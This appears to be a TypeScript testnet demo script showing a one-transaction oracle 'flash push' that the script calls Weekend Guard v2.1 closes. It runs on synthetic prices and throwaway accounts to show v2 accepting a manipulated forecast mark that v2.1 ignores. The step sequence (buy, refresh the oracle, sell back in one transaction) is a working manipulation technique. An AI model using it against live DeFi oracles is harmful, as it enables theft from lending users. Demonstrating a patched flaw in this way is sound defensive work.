// `npm run demo:attack:atomic`: the one-transaction "flash push" that Weekend Guard v2.1 closes, run on testnet.
// Fresh friendbot accounts, synthetic prices signed by a local test key and checked by the MOCK verifier (the same
// pattern as demo:attack). Nothing here touches the live deployment or its accounts.
//
//   1. deploy test USDC, the mock verifier, Weekend Bell (committed v3 build), Weekend Guard v2 (the code the live
//      Blend oracle ran until 23 Dec) and Weekend Guard v2.1 (its code now), both with the live weekend window plus
//      a market closure set to now, and the demo attacker contract (contracts/demo-attacker).
//   2. Friday reference $100 on both guards and a forecast market with the live v3 ranges (+-6%, b = 300 USDC).
//   3. Once the market's first mark has been in force for the averaging period, an honest refresh_mark on both.
//   4. One transaction (the attacker contract): buy the top range to push the forecast +6%, refresh_mark on both
//      guards, sell the same shares back. v2 stores the pushed mark (capped at +3%); v2.1 stores the 5-minute
//      time-weighted mark, which a trade in the same transaction cannot move. The attacker pays only the fees.
import { createHash } from "node:crypto";
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { parseArgs } from "node:util";
import { Asset, Keypair, Operation, xdr } from "@stellar/stellar-sdk";
import { CONTRACT_DIR, NETWORK_PASSPHRASE, ROOT } from "../config.ts";
import { priorBps } from "../prior.ts";
import { classicTx, friendbot, invoke, latestLedgerCloseTime, submitOp, sv, txLog, view } from "../soroban.ts";
import { SYNTHETIC_BANNER, SYNTHETIC_FEED_ID, SYNTHETIC_SYMBOL, TestSigner, syntheticMessage } from "../synthetic.ts";
import { WeekendBell } from "../wb.ts";
import { deployWasm, sleep, toBase, usdc } from "../util.ts";
import { demoClosure } from "./attack.ts";

const link = (kind: string, id: string) => `https://stellar.expert/explorer/testnet/${kind}/${id}`;
const GUARD_DIR = join(ROOT, "contracts", "weekend-guard", "dist");
/** The live v3 ranges (bps from Friday's close): the forecast cannot leave +-7%. */
export const LIVE_EDGES = [-600, -400, -250, -150, -50, 0, 50, 150, 250, 400, 600];
const px = (p?: bigint | null) => (p === undefined || p === null ? "none" : `$${(Number(p) / 1e7).toFixed(2)}`);

function wasmAt(path: string) {
  const wasm = readFileSync(path);
  const want = readFileSync(`${path}.sha256`, "utf8").trim().split(/\s+/)[0];
  const hash = createHash("sha256").update(wasm).digest();
  if (hash.toString("hex") !== want) throw new Error(`${path}: sha256 mismatch`);
  return { wasm, hash };
}
const struct = (fields: Record<string, xdr.ScVal>) => xdr.ScVal.scvMap(Object.keys(fields).sort()
  .map((k) => new xdr.ScMapEntry({ key: sv.sym(k), val: fields[k] })));
const variant = (name: string, ...v: xdr.ScVal[]) => xdr.ScVal.scvVec([sv.sym(name), ...v]);

interface Outcome { mark_before: bigint; mark_pushed: bigint; mark_after: bigint; snapshots: { price: bigint; timestamp: bigint }[]; paid: bigint; returned: bigint }

export async function cmdAttackAtomic(argv: string[]) {
  const { values } = parseArgs({ args: argv, options: {
    push: { type: "string", default: "600" },     // forecast push in bps (the live ranges reach +-7% at most)
    twap: { type: "string", default: "300" },     // v2.1 mark_twap (live: 300 s)
    interval: { type: "string", default: "300" }, // min_interval of both guards (live: 300 s)
    b: { type: "string", default: "300" },        // market depth (USDC; live weekend 2: 300)
  } });
  const pushBps = Number(values.push), twap = Number(values.twap), interval = Number(values.interval), b = Number(values.b);
  const t0 = Date.now();
  const step = (m: string) => console.log(`\n[${((Date.now() - t0) / 1000).toFixed(0).padStart(4)}s] ${m}`);
  console.log(`\n${"!".repeat(78)}\n!!  ${`${SYNTHETIC_BANNER}: prices are fake, signed by a local test key and`.padEnd(72)}!!\n!!  ${"checked by a MOCK verifier. Testnet only; fresh throwaway accounts.".padEnd(72)}!!\n${"!".repeat(78)}`);

  step("funding fresh accounts with friendbot (admin, attacker, 2 x spare XLM for rent)");
  const admin = Keypair.random(), attacker = Keypair.random(), spares = [Keypair.random(), Keypair.random()];
  await Promise.all([admin, attacker, ...spares].map((k) => friendbot(k.publicKey())));
  for (const s of spares) await classicTx(s, [Operation.accountMerge({ destination: admin.publicKey() })], "merge spare XLM");
  const usdcAsset = new Asset("USDC", admin.publicKey());
  const usdcSac = usdcAsset.contractId(NETWORK_PASSPHRASE);
  await submitOp(Operation.createStellarAssetContract({ asset: usdcAsset }), admin, "deploy USDC SAC");
  await classicTx(attacker, [Operation.changeTrust({ asset: usdcAsset })], "attacker trustline");
  await classicTx(admin, [Operation.payment({ destination: attacker.publicKey(), asset: usdcAsset, amount: "5000" })], "fund attacker");
  // the guards price a token; any address works as the asset id (it is never transferred)
  const stock = Keypair.random().publicKey();

  const signer = new TestSigner();
  step("deploying the MOCK verifier, Weekend Bell v3, Weekend Guard v2 and v2.1, and the demo attacker contract");
  const mv = wasmAt(join(ROOT, "contracts", "mock-verifier", "dist", "wb_mock_verifier.wasm"));
  const verifier = (await deployWasm(admin, mv.wasm, mv.hash, "mock verifier", [xdr.ScVal.scvBytes(signer.publicKey)])).contractId;
  const wbw = wasmAt(join(CONTRACT_DIR, "dist", "weekend_bell.wasm"));
  const wbId = (await deployWasm(admin, wbw.wasm, wbw.hash, "weekend_bell", [sv.addr(admin.publicKey()), sv.addr(usdcSac), sv.addr(verifier)])).contractId;
  const wb = new WeekendBell(wbId);
  await wb.setFeed(admin, SYNTHETIC_SYMBOL, SYNTHETIC_FEED_ID);
  const config = struct({
    max_age: sv.u64(30), mark_max_age: sv.u64(3_600), ref_max_age: sv.u64(4 * 86_400),
    band_bps: sv.u32(1_000), policy: variant("Refuse"), max_move_bps: sv.u32(300), min_interval: sv.u64(interval),
    fri_close: sv.u64(20 * 3_600), mon_open: sv.u64(14 * 3_600 + 1_800), min_publishers: sv.u32(3), resolution: sv.u32(300),
  });
  const closure = demoClosure(await latestLedgerCloseTime());
  const guards: { name: string; id: string; hash: string }[] = [];
  for (const [name, file] of [["v2", "wb_weekend_guard_v2.wasm"], ["v2.1", "wb_weekend_guard_v2_1.wasm"]]) {
    const w = wasmAt(join(GUARD_DIR, file));
    const id = (await deployWasm(admin, w.wasm, w.hash, `weekend guard ${name}`, [sv.addr(admin.publicKey()), sv.addr(verifier), sv.addr(wbId), config])).contractId;
    await invoke(id, "set_asset", [sv.addr(stock), struct({ feed_id: sv.u32(SYNTHETIC_FEED_ID), mark_asset: variant("Other", sv.sym(SYNTHETIC_SYMBOL)) })], admin);
    await invoke(id, "set_closures", [xdr.ScVal.scvVec([struct({ start: sv.u64(closure.start), end: sv.u64(closure.end) })])], admin);
    txLog[txLog.length - 1].label = `guard ${name} set_closures`;
    guards.push({ name, id, hash: w.hash.toString("hex") });
  }
  const [g2, g21] = guards;
  if (twap !== 300) await invoke(g21.id, "set_mark_twap", [sv.u64(twap)], admin);
  const aw = wasmAt(join(ROOT, "contracts", "demo-attacker", "dist", "wb_demo_attacker.wasm"));
  const attackerC = (await deployWasm(admin, aw.wasm, aw.hash, "demo attacker", [])).contractId;
  console.log(`  bell ${wbId}\n  guard v2 ${g2.id} (code ${g2.hash.slice(0, 12)}…)\n  guard v2.1 ${g21.id} (code ${g21.hash.slice(0, 12)}…, mark_twap ${twap} s)\n  attacker contract ${attackerC}`);

  step("Friday reference $100.00 (synthetic signed message) on both guards, and a forecast market with the live ranges");
  const nowUs = BigInt(Date.now()) * 1000n, refTs = nowUs - (nowUs % 200_000n);
  const ref = syntheticMessage(signer, refTs, 100, "regular");
  for (const g of guards) { await invoke(g.id, "refresh", [sv.bytes(ref)], admin); txLog[txLog.length - 1].label = `guard ${g.name} refresh`; }
  const closeTs = BigInt(Math.floor(Date.now() / 1000) + 2 * 3600);
  const cr = await wb.createMarket({
    funder: admin, admin, symbol: SYNTHETIC_SYMBOL, feedId: SYNTHETIC_FEED_ID, refPayloadHex: ref, refTsUs: refTs,
    openTsUs: (closeTs + 3600n) * 1_000_000n, closeTs, b: toBase(b), feeBps: 100, edges: LIVE_EDGES, prior: priorBps(0, 150, LIVE_EDGES), replay: false,
  });
  const created = Date.now();
  const market = Number(cr.value);
  const honestMark = (await wb.lastprice(SYNTHETIC_SYMBOL))?.price;
  console.log(`  market ${market}, b = ${b} USDC, forecast ${px(honestMark)}`);

  const waitFirst = created + (Math.max(twap, 36) + 15) * 1000 - Date.now();
  step(`waiting ${Math.ceil(waitFirst / 1000)} s: v2.1 averages the last ${twap} s, so the market's first mark must be that old`);
  await sleep(Math.max(0, waitFirst));
  const honest: Record<string, bigint> = {};
  for (const g of guards) {
    const r = await invoke<{ price: bigint }>(g.id, "refresh_mark", [sv.addr(stock)], admin);
    txLog[txLog.length - 1].label = `guard ${g.name} honest refresh_mark`;
    honest[g.name] = BigInt(r.value.price);
    console.log(`  guard ${g.name} honest snapshot ${px(honest[g.name])} (tx ${r.hash})`);
  }

  step(`waiting ${interval + 10} s (min_interval) for the next snapshot slot`);
  await sleep((interval + 10) * 1000);
  const mc = await view<{ bucket: number; shares: bigint; cost: bigint }>(wbId, "mark_cost", sv.u32(market), sv.i32(pushBps));
  const shares = Array<bigint>(LIVE_EDGES.length + 1).fill(0n);
  shares[Number(mc.bucket)] = BigInt(mc.shares);
  const bal = async () => BigInt(await view<bigint>(usdcSac, "balance", sv.addr(attacker.publicKey())));
  const before = await bal();
  step(`ONE transaction: buy the top range (+${pushBps / 100}%, ${usdc(BigInt(mc.cost))} USDC), refresh_mark on v2 and v2.1, sell it all back`);
  const r = await invoke<Outcome>(attackerC, "push", [
    sv.addr(attacker.publicKey()), sv.addr(wbId), sv.u32(market), variant("Other", sv.sym(SYNTHETIC_SYMBOL)),
    sv.vecI128(shares), sv.i128((BigInt(mc.cost) * 102n) / 100n + 1n),
    xdr.ScVal.scvVec([sv.addr(g2.id), sv.addr(g21.id)]), sv.addr(stock),
  ], attacker);
  txLog[txLog.length - 1].label = "atomic push (buy, refresh x2, sell)";
  const o = r.value;
  const lost = before - (await bal());
  const [s2, s21] = o.snapshots.map((s) => BigInt(s.price));
  const q = async (id: string) => {
    const [v, p] = await view<[unknown, { price: bigint } | null]>(id, "quote", variant("Stellar", sv.addr(stock)));
    return `${Array.isArray(v) ? String(v[0]) : String(v)} ${px(p?.price)}`;
  };
  console.log(`  tx ${r.hash}
  forecast: ${px(o.mark_before)} before, ${px(o.mark_pushed)} mid-transaction, ${px(o.mark_after)} after
  guard v2   stored ${px(s2)}  (honest ${px(honest.v2)}): now serves ${await q(g2.id)}
  guard v2.1 stored ${px(s21)}  (honest ${px(honest["v2.1"])}): now serves ${await q(g21.id)}
  attacker: paid ${usdc(BigInt(o.paid))} USDC, got ${usdc(BigInt(o.returned))} back, net cost ${usdc(lost)} USDC (the 1% fees)`);
  const ok = s21 === honest["v2.1"] && s2 > honest.v2 && BigInt(o.mark_after) === BigInt(o.mark_before);
  console.log(`\n  ${ok ? "RESULT: v2 took the flash push, v2.1 ignored it." : "RESULT: unexpected, see above."}`);
  if (!ok) process.exitCode = 1;

  step("done");
  console.log(`  contracts\n    Weekend Bell     ${link("contract", wbId)}\n    Guard v2         ${link("contract", g2.id)}\n    Guard v2.1       ${link("contract", g21.id)}\n    attacker         ${link("contract", attackerC)}\n    mock verifier    ${link("contract", verifier)}  (MOCK: synthetic prices)\n  transactions`);
  for (const t of txLog) console.log(`    ${t.label.padEnd(36)} ${link("tx", t.hash)}`);
  console.log(`\n  ${SYNTHETIC_BANNER}. Total ${((Date.now() - t0) / 1000).toFixed(0)} s.`);
}
